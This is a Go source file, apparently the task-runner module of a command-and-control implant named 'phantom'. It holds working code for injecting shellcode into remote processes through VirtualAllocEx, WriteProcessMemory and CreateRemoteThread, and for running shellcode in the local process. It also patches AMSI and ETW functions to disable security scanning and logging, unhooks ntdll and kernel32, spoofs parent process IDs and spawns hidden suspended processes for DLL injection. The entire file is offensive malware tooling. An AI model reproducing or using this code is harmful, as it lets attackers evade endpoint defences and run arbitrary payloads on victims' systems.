package taskrunner


import (
	"bytes"
	"encoding/binary"

	"log"
	"os/exec"
	"runtime"
	"strings"
	"time"
	"unsafe"

	"syscall"

	"github.com/cryptdefender3232/phantom/implant/phantom/spoof"

	"github.com/cryptdefender3232/phantom/implant/phantom/evasion"
	"github.com/cryptdefender3232/phantom/implant/phantom/version"


	"github.com/cryptdefender3232/phantom/implant/phantom/syscalls"
	"golang.org/x/sys/windows"
)

var (
	ntdllPath       = "C:\\Windows\\System32\\ntdll.dll"
	kernel32dllPath = "C:\\Windows\\System32\\kernel32.dll"
	CurrentToken    windows.Token
)

func sysAlloc(size int, rwxPages bool) (uintptr, error) {
	perms := windows.PAGE_EXECUTE_READWRITE
	if !rwxPages {
		perms = windows.PAGE_READWRITE
	}
	n := uintptr(size)
	addr, err := windows.VirtualAlloc(uintptr(0), n, windows.MEM_RESERVE|windows.MEM_COMMIT, uint32(perms))
	if addr == 0 {
		return 0, err
	}
	return addr, nil
}

func injectTask(processHandle windows.Handle, data []byte, rwxPages bool) (windows.Handle, error) {
	var (
		err          error
		remoteAddr   uintptr
		threadHandle windows.Handle
	)
	dataSize := len(data)
	log.Println("allocating remote process memory ...")
	if rwxPages {
		remoteAddr, err = syscalls.VirtualAllocEx(processHandle, uintptr(0), uintptr(uint32(dataSize)), windows.MEM_COMMIT|windows.MEM_RESERVE, windows.PAGE_EXECUTE_READWRITE)
	} else {
		remoteAddr, err = syscalls.VirtualAllocEx(processHandle, uintptr(0), uintptr(uint32(dataSize)), windows.MEM_COMMIT|windows.MEM_RESERVE, windows.PAGE_READWRITE)
	}
	log.Printf("virtualallocex returned: remoteAddr = %v, err = %v", remoteAddr, err)
	if err != nil {
		log.Println("[!] failed to allocate remote process memory")
		return threadHandle, err
	}

	var nLength uintptr
	err = syscalls.WriteProcessMemory(processHandle, remoteAddr, &data[0], uintptr(uint32(dataSize)), &nLength)
	log.Printf("writeprocessmemory returned: err = %v", err)
	if err != nil {
		log.Printf("[!] failed to write data into remote process")
		return threadHandle, err
	}
	if !rwxPages {
		var oldProtect uint32
		err = syscalls.VirtualProtectEx(processHandle, remoteAddr, uintptr(uint(dataSize)), windows.PAGE_EXECUTE_READ, &oldProtect)
		if err != nil {
			log.Println("VirtualProtectEx failed:", err)
			return threadHandle, err
		}
	}
	log.Println("successfully injected data, starting remote thread ....")
	attr := new(windows.SecurityAttributes)
	var lpThreadId uint32
	threadHandle, err = syscalls.CreateRemoteThread(processHandle, attr, uint32(0), remoteAddr, 0, 0, &lpThreadId)
	log.Printf("createremotethread returned:  err = %v", err)
	if err != nil {
		log.Printf("[!] failed to create remote thread")
		return threadHandle, err
	}
	return threadHandle, nil
}

func RemoteTask(processID int, data []byte, rwxPages bool) error {
	var lpTargetHandle windows.Handle
	err := refresh()
	if err != nil {
		return err
	}
	processHandle, err := windows.OpenProcess(syscalls.PROCESS_DUP_HANDLE, false, uint32(processID))
	if processHandle == 0 {
		return err
	}
	currentProcHandle := windows.CurrentProcess()
	err = windows.DuplicateHandle(processHandle, currentProcHandle, currentProcHandle, &lpTargetHandle, 0, false, syscalls.DUPLICATE_SAME_ACCESS)
	if err != nil {
		log.Println("DuplicateHandle failed")
		return err
	}
	_, err = injectTask(lpTargetHandle, data, rwxPages)
	if err != nil {
		return err
	}
	return nil
}

func LocalTask(data []byte, rwxPages bool) error {
	var err error
	if runtime.GOARCH == "amd64" {
		err = refresh()
		if err != nil {
			return err
		}
	}
	size := len(data)
	addr, _ := sysAlloc(size, rwxPages)
	for index := 0; index < size; index++ {
		*(*byte)(unsafe.Pointer(addr + uintptr(index))) = data[index]
	}
	if !rwxPages {
		var oldProtect uint32
		err = windows.VirtualProtect(addr, uintptr(size), windows.PAGE_EXECUTE_READ, &oldProtect)
		if err != nil {
			log.Println("VirtualProtect failed:", err)
			return err
		}
	}
	log.Printf("creating local thread with start address: 0x%08x", addr)
	var lpThreadId uint32
	_, err = syscalls.CreateThread(nil, 0, addr, uintptr(0), 0, &lpThreadId)
	if err != nil {
		log.Printf("CreateThread failed: %v\n", err)
	}
	return err
}

func patchAmsi() error {
	amsiDLL := windows.NewLazyDLL("amsi.dll")
	amsiScanBuffer := amsiDLL.NewProc("AmsiScanBuffer")
	amsiInitialize := amsiDLL.NewProc("AmsiInitialize")
	amsiScanString := amsiDLL.NewProc("AmsiScanString")

	amsiAddr := []uintptr{
		amsiScanBuffer.Addr(),
		amsiInitialize.Addr(),
		amsiScanString.Addr(),
	}
	patch := byte(0xC3)
	for _, addr := range amsiAddr {
		if *(*byte)(unsafe.Pointer(addr)) != patch {
			log.Println("Patching AMSI")
			var oldProtect uint32
			err := windows.VirtualProtect(addr, 1, windows.PAGE_READWRITE, &oldProtect)
			if err != nil {
				log.Println("VirtualProtect failed:", err)
				return err
			}
			*(*byte)(unsafe.Pointer(addr)) = 0xC3
			err = windows.VirtualProtect(addr, 1, oldProtect, &oldProtect)
			if err != nil {
				log.Println("VirtualProtect (restauring) failed:", err)
				return err
			}
		}
	}
	return nil
}

func patchEtw() error {
	ntdll := windows.NewLazyDLL("ntdll.dll")
	etwEventWriteProc := ntdll.NewProc("EtwEventWrite")

	patch := byte(0xC3)
	if *(*byte)(unsafe.Pointer(etwEventWriteProc.Addr())) != patch {
		log.Println("Patching ETW")
		var oldProtect uint32
		err := windows.VirtualProtect(etwEventWriteProc.Addr(), 1, windows.PAGE_READWRITE, &oldProtect)
		if err != nil {
			log.Println("VirtualProtect failed:", err)
			return err
		}
		*(*byte)(unsafe.Pointer(etwEventWriteProc.Addr())) = 0xC3
		err = windows.VirtualProtect(etwEventWriteProc.Addr(), 1, oldProtect, &oldProtect)
		if err != nil {
			log.Println("VirtualProtect (restauring) failed:", err)
			return err
		}
	}
	return nil
}

func InProcExecuteAssembly(assemblyBytes []byte, assemblyArgs []string, runtime string, amsiBypass bool, etwBypass bool) (string, error) {
	if amsiBypass {
		err := patchAmsi()
		if err != nil {
			return "", err
		}
	}

	if etwBypass {
		err := patchEtw()
		if err != nil {
			return "", err
		}
	}

	return LoadAssembly(assemblyBytes, assemblyArgs, runtime)
}

func ExecuteAssembly(data []byte, process string, processArgs []string, ppid uint32) (string, error) {
	var (
		stdoutBuf, stderrBuf bytes.Buffer
		lpTargetHandle       windows.Handle
	)
	cmd, err := startProcess(process, processArgs, ppid, &stdoutBuf, &stderrBuf, true)
	if err != nil {
		log.Println("Could not start process:", process)
		return "", err
	}
	pid := cmd.Process.Pid
	log.Printf("[*] %s started, pid = %d\n", process, pid)
	handle, err := windows.OpenProcess(syscalls.PROCESS_DUP_HANDLE, true, uint32(pid))
	if err != nil {
		return "", err
	}
	defer windows.CloseHandle(handle)
	defer windows.CloseHandle(lpTargetHandle)
	currentProcHandle := windows.CurrentProcess()

	err = windows.DuplicateHandle(handle, currentProcHandle, currentProcHandle, &lpTargetHandle, 0, false, syscalls.DUPLICATE_SAME_ACCESS)
	if err != nil {
		log.Println("DuplicateHandle failed")
		return "", err
	}
	threadHandle, err := injectTask(lpTargetHandle, data, false)
	if err != nil {
		return "", err
	}
	err = waitForCompletion(threadHandle)
	if err != nil {
		return "", err
	}
	err = cmd.Process.Kill()
	if err != nil {
		log.Printf("Kill failed: %s\n", err.Error())
	}
	return stdoutBuf.String() + stderrBuf.String(), nil
}

func SpawnDll(procName string, processArgs []string, ppid uint32, data []byte, offset uint32, args []string, kill bool) (string, error) {
	var lpTargetHandle windows.Handle
	err := refresh()
	if err != nil {
		return "", err
	}
	var stdoutBuff bytes.Buffer
	var stderrBuff bytes.Buffer
	cmd, err := startProcess(procName, processArgs, ppid, &stdoutBuff, &stderrBuff, true)
	if err != nil {
		return "", err
	}
	pid := cmd.Process.Pid
	log.Printf("[*] %s started, pid = %d\n", procName, pid)
	handle, err := windows.OpenProcess(syscalls.PROCESS_DUP_HANDLE, true, uint32(pid))
	if err != nil {
		return "", err
	}
	currentProcHandle := windows.CurrentProcess()
	err = windows.DuplicateHandle(handle, currentProcHandle, currentProcHandle, &lpTargetHandle, 0, false, syscalls.DUPLICATE_SAME_ACCESS)
	if err != nil {
		log.Println("DuplicateHandle failed")
		return "", err
	}
	defer windows.CloseHandle(handle)
	defer windows.CloseHandle(lpTargetHandle)
	dataAddr, err := allocAndWrite(data, lpTargetHandle, uint32(len(data)))
	argAddr := uintptr(0)
	argsStr := strings.Join(args, " ")
	if len(argsStr) > 0 {
		log.Printf("Args: %s\n", argsStr)
		argsArray := []byte(argsStr)
		argAddr, err = allocAndWrite(argsArray, lpTargetHandle, uint32(len(argsArray)))
		if err != nil {
			return "", err
		}
	}
	log.Printf("[*] Args addr: 0x%08x\n", argAddr)
	startAddr := uintptr(dataAddr) + uintptr(offset)
	threadHandle, err := protectAndExec(lpTargetHandle, dataAddr, startAddr, argAddr, uint32(len(data)))
	if err != nil {
		return "", err
	}
	log.Printf("[*] RemoteThread started. Waiting for execution to finish.\n")

	if kill {
		err = waitForCompletion(threadHandle)
		if err != nil {
			return "", err
		}
		log.Printf("[*] Thread completed execution, attempting to kill remote process\n")
		cmd.Process.Kill()
		return stdoutBuff.String() + stderrBuff.String(), nil
	}
	return "", nil
}

func Sideload(procName string, procArgs []string, ppid uint32, data []byte, args []string, kill bool) (string, error) {
	return SpawnDll(procName, procArgs, ppid, data, 0, []string{""}, kill)
}

func refresh() error {
	if version.GetVersion() != "6.3 build 9600" {
		err := evasion.RefreshPE(ntdllPath)
		if err != nil {
			log.Printf("RefreshPE on ntdll failed: %v\n", err)
			return err
		}
		err = evasion.RefreshPE(kernel32dllPath)
		if err != nil {
			log.Printf("RefreshPE on kernel32 failed: %v\n", err)
			return err
		}
	}
	return nil
}

func startProcess(proc string, args []string, ppid uint32, stdout *bytes.Buffer, stderr *bytes.Buffer, suspended bool) (*exec.Cmd, error) {
	var cmd *exec.Cmd
	if len(args) > 0 {
		cmd = exec.Command(proc, args...)
	} else {
		cmd = exec.Command(proc)
	}
	cmd.SysProcAttr = &windows.SysProcAttr{
		Token:      syscall.Token(CurrentToken),
		HideWindow: true,
	}
	err := spoof.SpoofParent(ppid, cmd)
	if err != nil {
		log.Printf("could not spoof parent PID: %v\n", err)
	}
	cmd.Stdout = stdout
	cmd.Stderr = stderr
	if suspended {
		cmd.SysProcAttr.CreationFlags = windows.CREATE_SUSPENDED
	}
	err = cmd.Start()
	if err != nil {
		log.Println("Could not start process:", proc)
		return nil, err
	}
	return cmd, nil
}

func waitForCompletion(threadHandle windows.Handle) error {
	for {
		var code uint32
		err := syscalls.GetExitCodeThread(threadHandle, &code)
		if err != nil && !strings.Contains(err.Error(), "operation completed successfully") {
			log.Printf("[-] Error when waiting for remote thread to exit: %s\n", err.Error())
			return err
		}
		log.Printf("[!] Error: %v, code: %d\n", err, code)
		if code == syscalls.STILL_ACTIVE {
			time.Sleep(time.Second)
		} else {
			break
		}
	}
	return nil
}

func allocAndWrite(data []byte, handle windows.Handle, size uint32) (dataAddr uintptr, err error) {
	dataAddr, err = syscalls.VirtualAllocEx(handle, uintptr(0), uintptr(size), windows.MEM_COMMIT|windows.MEM_RESERVE, windows.PAGE_READWRITE)
	if err != nil {
		return
	}
	var nLength uintptr
	err = syscalls.WriteProcessMemory(handle, dataAddr, &data[0], uintptr(uint32(len(data))), &nLength)
	if err != nil {
		return
	}
	return
}

func protectAndExec(handle windows.Handle, startAddr uintptr, threadStartAddr uintptr, argAddr uintptr, dataLen uint32) (threadHandle windows.Handle, err error) {
	var oldProtect uint32
	err = syscalls.VirtualProtectEx(handle, startAddr, uintptr(dataLen), windows.PAGE_EXECUTE_READ, &oldProtect)
	if err != nil {
		log.Println("VirtualProtectEx failed:", err)
		return
	}
	attr := new(windows.SecurityAttributes)
	var lpThreadId uint32
	log.Printf("Starting thread at 0x%08x\n", startAddr)
	threadHandle, err = syscalls.CreateRemoteThread(handle, attr, 0, threadStartAddr, argAddr, 0, &lpThreadId)
	if err != nil {
		return
	}
	return
}

func convertIntToByteArr(num int) []byte {
	buff := make([]byte, 4)
	binary.LittleEndian.PutUint32(buff, uint32(num))
	return buff
}
